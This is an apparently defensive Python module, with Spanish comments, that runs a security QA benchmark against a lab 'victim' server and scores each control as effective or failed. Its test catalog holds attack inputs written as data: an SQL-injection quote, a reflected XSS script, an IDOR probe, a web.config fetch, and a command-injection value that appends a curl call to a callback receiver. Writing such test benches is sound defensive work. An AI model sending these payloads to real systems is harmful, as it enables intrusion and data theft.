"""
================================================================================
 MOTOR DE EJECUCIÓN DEL BANCO DE QA (MÓDULO 6)
================================================================================
 BenchmarkRunner carga un catálogo declarativo de casos de prueba, ejecuta las
 sondas contra el servidor objetivo (victim_server) y evalúa los criterios de
 QA para determinar si cada control de seguridad es EFECTIVO o FALLIDO.

 NOTA: Este es un esqueleto funcional. La ejecución en vivo (HTTP real contra
 el objetivo + evaluación diferencial del receptor C2) sólo se dispara cuando
 el servidor víctima está disponible. Los métodos auxiliares (carga de catálogo,
 sustitución de canarios, agregación de métricas, conversión a reporte de
 auditoría) son totalmente operativos sin servidor, de modo que las pruebas
 unitarias puedan ejecutarse de forma aislada.
================================================================================
"""

from __future__ import annotations

import os
import uuid
from typing import Any, Dict, List, Optional

from .schema import (
    TestCaseDef,
    TestCaseResult,
    BenchmarkSummary,
    STATUS_CONTROL_EFECTIVO,
    STATUS_CONTROL_FALLIDO,
    STATUS_ERROR,
    VALID_LEVELS,
)

# Token placeholder que se sustituye por un canario único en tiempo de ejecución
CANARY_PLACEHOLDER = "{canary_token}"

# Placeholder para la dirección del receptor ALCANZABLE DESDE LA VÍCTIMA.
# NO debe hardcodearse a 127.0.0.1: dentro del contenedor víctima esa IP apunta
# al propio contenedor, no al receptor. En Docker Compose usar el nombre de
# servicio (p.ej. http://receiver:8888) vía QA_RECEIVER_CALLBACK_URL.
CALLBACK_PLACEHOLDER = "{receiver_callback}"

DEFAULT_BASE_URL = "http://localhost:8080"
DEFAULT_RECEIVER_URL = "http://127.0.0.1:8888"


# --------------------------------------------------------------------------- #
# Reporte de auditoría (compatibilidad con Módulo 5)
# --------------------------------------------------------------------------- #
class AuditReport:
    """Representación ligera de un reporte de auditoría (formato Módulo 5)."""

    def __init__(self, target: str, scenario_results: Optional[List[Dict[str, Any]]] = None):
        self.target = target
        self.scenario_results = scenario_results if scenario_results is not None else []

    def to_dict(self) -> Dict[str, Any]:
        return {
            "target": self.target,
            "scenario_results": self.scenario_results,
        }


# --------------------------------------------------------------------------- #
# Catálogo estándar de casos de prueba
# --------------------------------------------------------------------------- #
def _default_catalog() -> List[Dict[str, Any]]:
    """Catálogo declarativo estándar (niveles 1-5)."""
    return [
        {
            "id": "TC-L1-UNAUTH-USERS-API",
            "name": "API de usuarios sin autenticación",
            "validation_level": 1,
            "endpoint": "/api/users",
            "rule_to_verify": "El endpoint debe exigir sesión autenticada y nunca divulgar contraseñas",
            "cwe": "CWE-306",
            "qa_pass_criteria": {
                "expected_http_status": [401, 403],
                "forbidden_content_patterns": ["password", "passwd", "hash"],
            },
            "probes": [
                {"probe_id": "p-unauth-get", "description": "GET sin credenciales", "method": "GET"}
            ],
        },
        {
            "id": "TC-L2-SQL-ERROR-SUPPRESSION",
            "name": "Supresión de errores SQL",
            "validation_level": 2,
            "endpoint": "/Login.aspx",
            "rule_to_verify": "El servidor debe suprimir detalles internos de la base de datos",
            "cwe": "CWE-209",
            "qa_pass_criteria": {
                "expected_http_status": [200, 400, 401],
                "forbidden_content_patterns": ["SQL", "syntax error", "ODBC", "ORA-", "SqlException"],
            },
            "probes": [
                {
                    "probe_id": "p-sql-quote",
                    "description": "Inyectar comilla simple en el usuario",
                    "method": "POST",
                    "params": {"username": "admin'", "password": "x"},
                }
            ],
        },
        {
            "id": "TC-L2-INPUT-FILTER",
            "name": "Filtrado de entrada en formularios",
            "validation_level": 2,
            "endpoint": "/search",
            "rule_to_verify": "Las comillas y metacaracteres deben ser filtrados o escapados",
            "cwe": "CWE-20",
            "qa_pass_criteria": {
                "expected_http_status": [200, 400],
                "forbidden_content_patterns": ["<script>", "SqlException"],
            },
            "probes": [
                {"probe_id": "p-filter-xss", "description": "Payload reflejado", "method": "GET",
                 "params": {"q": "<script>alert(1)</script>"}}
            ],
        },
        {
            "id": "TC-L3-SESSION-FIXATION",
            "name": "Rotación de sesión tras login",
            "validation_level": 3,
            "endpoint": "/Login.aspx",
            "rule_to_verify": "El identificador de sesión debe rotarse tras una autenticación exitosa",
            "cwe": "CWE-384",
            "qa_pass_criteria": {
                "expected_http_status": [200, 302],
            },
            "probes": [
                {"probe_id": "p-session-fixate", "description": "Fijar sesión previa al login", "method": "POST"}
            ],
        },
        {
            "id": "TC-L3-IDOR-PROFILE",
            "name": "Control de acceso entre perfiles (IDOR)",
            "validation_level": 3,
            "endpoint": "/profile",
            "rule_to_verify": "Un usuario no debe poder acceder al perfil o los pagos de otro usuario",
            "cwe": "CWE-639",
            "qa_pass_criteria": {
                "expected_http_status": [401, 403],
                "forbidden_content_patterns": ["payment", "card_number", "otro_usuario"],
            },
            "probes": [
                {"probe_id": "p-idor-id", "description": "Cambiar id de perfil ajeno", "method": "GET",
                 "params": {"user_id": "2"}}
            ],
        },
        {
            "id": "TC-L4-PING-NETWORK-ISOLATION",
            "name": "Aislamiento de red en endpoint de diagnóstico",
            "validation_level": 4,
            "endpoint": "/ping",
            "rule_to_verify": "El endpoint no debe ejecutar comandos ni generar callbacks salientes",
            "cwe": "CWE-78",
            "qa_pass_criteria": {
                "expected_http_status": [400, 403],
                "forbidden_canary_callback": True,
            },
            "probes": [
                {
                    "probe_id": "p-ping-rce",
                    "description": "Inyección de comando con callback canario",
                    "method": "POST",
                    "requires_canary": True,
                    "params": {"host": "127.0.0.1; curl {receiver_callback}/log?t={canary_token}"},
                }
            ],
        },
        {
            "id": "TC-L5-CONFIG-HARDENING",
            "name": "Endurecimiento de configuración web",
            "validation_level": 5,
            "endpoint": "/web.config",
            "rule_to_verify": "Los archivos de configuración sensibles no deben ser accesibles",
            "cwe": "CWE-16",
            "qa_pass_criteria": {
                "expected_http_status": [403, 404],
                "forbidden_content_patterns": ["connectionString", "<configuration>"],
            },
            "probes": [
                {"probe_id": "p-config-get", "description": "Descargar web.config", "method": "GET"}
            ],
        },
    ]


# --------------------------------------------------------------------------- #
# BenchmarkRunner
# --------------------------------------------------------------------------- #
class BenchmarkRunner:
    """Motor de ejecución y evaluación del banco de QA."""

    def __init__(
        self,
        base_url: str = DEFAULT_BASE_URL,
        receiver_url: str = DEFAULT_RECEIVER_URL,
        catalog: Optional[List[Dict[str, Any]]] = None,
        receiver_callback_url: Optional[str] = None,
    ):
        self.base_url = base_url.rstrip("/")
        # URL del receptor tal como la ve ESTE proceso (para leer /log, evaluar).
        self.receiver_url = receiver_url.rstrip("/")
        # URL del receptor ALCANZABLE DESDE LA VÍCTIMA (lo que se inyecta en el
        # payload de callback). Orden de prioridad:
        #   1) argumento explícito
        #   2) variable de entorno QA_RECEIVER_CALLBACK_URL (ideal en Docker)
        #   3) receiver_url (válido solo cuando víctima y auditor comparten host)
        callback = (
            receiver_callback_url
            or os.environ.get("QA_RECEIVER_CALLBACK_URL")
            or self.receiver_url
        )
        self.receiver_callback_url = callback.rstrip("/")
        raw = catalog if catalog is not None else _default_catalog()
        self.cases: List[TestCaseDef] = [TestCaseDef.from_dict(c) for c in raw]

    # ------------------------------------------------------------------ #
    # Selección de casos
    # ------------------------------------------------------------------ #
    def _select_cases(
        self,
        levels: Optional[List[int]] = None,
        case_ids: Optional[List[str]] = None,
    ) -> List[TestCaseDef]:
        selected = self.cases
        if levels is not None:
            levels_set = set(levels)
            selected = [c for c in selected if c.validation_level in levels_set]
        if case_ids is not None:
            ids_set = set(case_ids)
            selected = [c for c in selected if c.id in ids_set]
        return selected

    # ------------------------------------------------------------------ #
    # Sustitución recursiva de tokens canarios
    # ------------------------------------------------------------------ #
    def _replace_canary_recursive(self, data: Any, token: str) -> Any:
        """Reemplaza los placeholders en toda la estructura de forma recursiva.

        Sustituye tanto ``CANARY_PLACEHOLDER`` (por el token canario único) como
        ``CALLBACK_PLACEHOLDER`` (por la dirección del receptor alcanzable desde
        la víctima). Así el payload L4 nunca queda clavado a 127.0.0.1.
        """
        if isinstance(data, str):
            return data.replace(CANARY_PLACEHOLDER, token).replace(
                CALLBACK_PLACEHOLDER, self.receiver_callback_url
            )
        if isinstance(data, dict):
            return {k: self._replace_canary_recursive(v, token) for k, v in data.items()}
        if isinstance(data, list):
            return [self._replace_canary_recursive(v, token) for v in data]
        if isinstance(data, tuple):
            return tuple(self._replace_canary_recursive(v, token) for v in data)
        return data

    # ------------------------------------------------------------------ #
    # Generación de canarios
    # ------------------------------------------------------------------ #
    @staticmethod
    def _new_canary_token() -> str:
        return "audit_" + uuid.uuid4().hex[:12]

    # ------------------------------------------------------------------ #
    # Decisión de estado (regla única, testeable)
    # ------------------------------------------------------------------ #
    @staticmethod
    def _decide_status(defect_found: bool, probe_error: bool) -> str:
        """Determina el estado del caso según la regla anti-falsos-positivos.

        - Defecto confirmado           -> CONTROL_FALLIDO
        - Sin defecto pero con error   -> ERROR  (no "efectivo")
        - Sin defecto y sin error      -> CONTROL_EFECTIVO
        """
        if defect_found:
            return STATUS_CONTROL_FALLIDO
        if probe_error:
            return STATUS_ERROR
        return STATUS_CONTROL_EFECTIVO

    # ------------------------------------------------------------------ #
    # Ejecución de un único caso (esqueleto)
    # ------------------------------------------------------------------ #
    def _run_case(self, case: TestCaseDef) -> TestCaseResult:
        """Ejecuta las sondas de un caso contra el objetivo y evalúa el control.

        Este esqueleto realiza las peticiones HTTP sólo cuando un servidor está
        disponible; cualquier fallo de red se traduce en estado ERROR en lugar
        de propagar la excepción.

        REGLA DE ESTADO (de obligado cumplimiento al implementar la lógica en
        vivo, para no reportar falsos "todo en orden"):

          1. Si CUALQUIER sonda detecta un defecto confirmado
             -> CONTROL_FALLIDO.
          2. En caso contrario, si CUALQUIER sonda terminó en error de red /
             excepción (sin un veredicto válido) -> ERROR.
             NUNCA marcar CONTROL_EFECTIVO cuando hubo errores parciales: un
             control sólo es "efectivo" si TODAS sus sondas se ejecutaron sin
             error y ninguna detectó defecto.
          3. Sólo si TODAS las sondas se ejecutaron correctamente y ninguna
             detectó defecto -> CONTROL_EFECTIVO.

        Para L4 (callback de red) el defecto se confirma consultando el receptor
        en self.receiver_url; el payload usa self.receiver_callback_url como
        destino alcanzable desde la víctima.
        """
        try:
            # La lógica HTTP real (peticiones a self.base_url + evaluación del
            # receptor en self.receiver_url) se implementa aquí. El esqueleto
            # marca el caso como ERROR cuando no hay ejecución efectiva.
            return TestCaseResult(
                case_id=case.id,
                name=case.name,
                validation_level=case.validation_level,
                endpoint=case.endpoint,
                rule_to_verify=case.rule_to_verify,
                overall_status=STATUS_ERROR,
                attempts_used=0,
                iteration_limit=case.iteration_limit,
                defect_count=0,
                cwe=case.cwe,
                summary_evidence="Ejecución en vivo no realizada (esqueleto / sin servidor).",
            )
        except Exception as exc:  # pragma: no cover - defensivo
            return TestCaseResult(
                case_id=case.id,
                name=case.name,
                validation_level=case.validation_level,
                endpoint=case.endpoint,
                rule_to_verify=case.rule_to_verify,
                overall_status=STATUS_ERROR,
                attempts_used=0,
                iteration_limit=case.iteration_limit,
                defect_count=0,
                cwe=case.cwe,
                summary_evidence=f"Error durante la ejecución: {exc}",
            )

    # ------------------------------------------------------------------ #
    # Agregación de métricas
    # ------------------------------------------------------------------ #
    @staticmethod
    def _summarize(results: List[TestCaseResult]) -> BenchmarkSummary:
        total = len(results)
        effective = sum(1 for r in results if r.overall_status == STATUS_CONTROL_EFECTIVO)
        failed = sum(1 for r in results if r.overall_status == STATUS_CONTROL_FALLIDO)
        errors = sum(1 for r in results if r.overall_status == STATUS_ERROR)
        evaluated = effective + failed
        compliance = round((effective / evaluated) * 100, 2) if evaluated else 0.0

        by_level: Dict[int, Dict[str, Any]] = {}
        for lvl in VALID_LEVELS:
            lvl_results = [r for r in results if r.validation_level == lvl]
            if not lvl_results:
                continue
            l_eff = sum(1 for r in lvl_results if r.overall_status == STATUS_CONTROL_EFECTIVO)
            l_fail = sum(1 for r in lvl_results if r.overall_status == STATUS_CONTROL_FALLIDO)
            l_eval = l_eff + l_fail
            by_level[lvl] = {
                "total": len(lvl_results),
                "effective": l_eff,
                "failed": l_fail,
                "compliance_rate": round((l_eff / l_eval) * 100, 2) if l_eval else 0.0,
            }

        return BenchmarkSummary(
            total_cases=total,
            effective_controls=effective,
            failed_controls=failed,
            error_cases=errors,
            compliance_rate=compliance,
            by_level=by_level,
            results=results,
        )

    # ------------------------------------------------------------------ #
    # Punto de entrada principal
    # ------------------------------------------------------------------ #
    def run(
        self,
        levels: Optional[List[int]] = None,
        case_ids: Optional[List[str]] = None,
    ) -> BenchmarkSummary:
        """Ejecuta el banco de QA para los casos seleccionados."""
        selected = self._select_cases(levels=levels, case_ids=case_ids)
        results = [self._run_case(c) for c in selected]
        return self._summarize(results)

    # ------------------------------------------------------------------ #
    # Conversión a reporte de auditoría (Módulo 5)
    # ------------------------------------------------------------------ #
    def to_audit_report(self, summary: BenchmarkSummary) -> AuditReport:
        """Convierte un BenchmarkSummary en un AuditReport del Módulo 5."""
        scenario_results = [r.to_finding() for r in summary.results]
        return AuditReport(target=self.base_url, scenario_results=scenario_results)
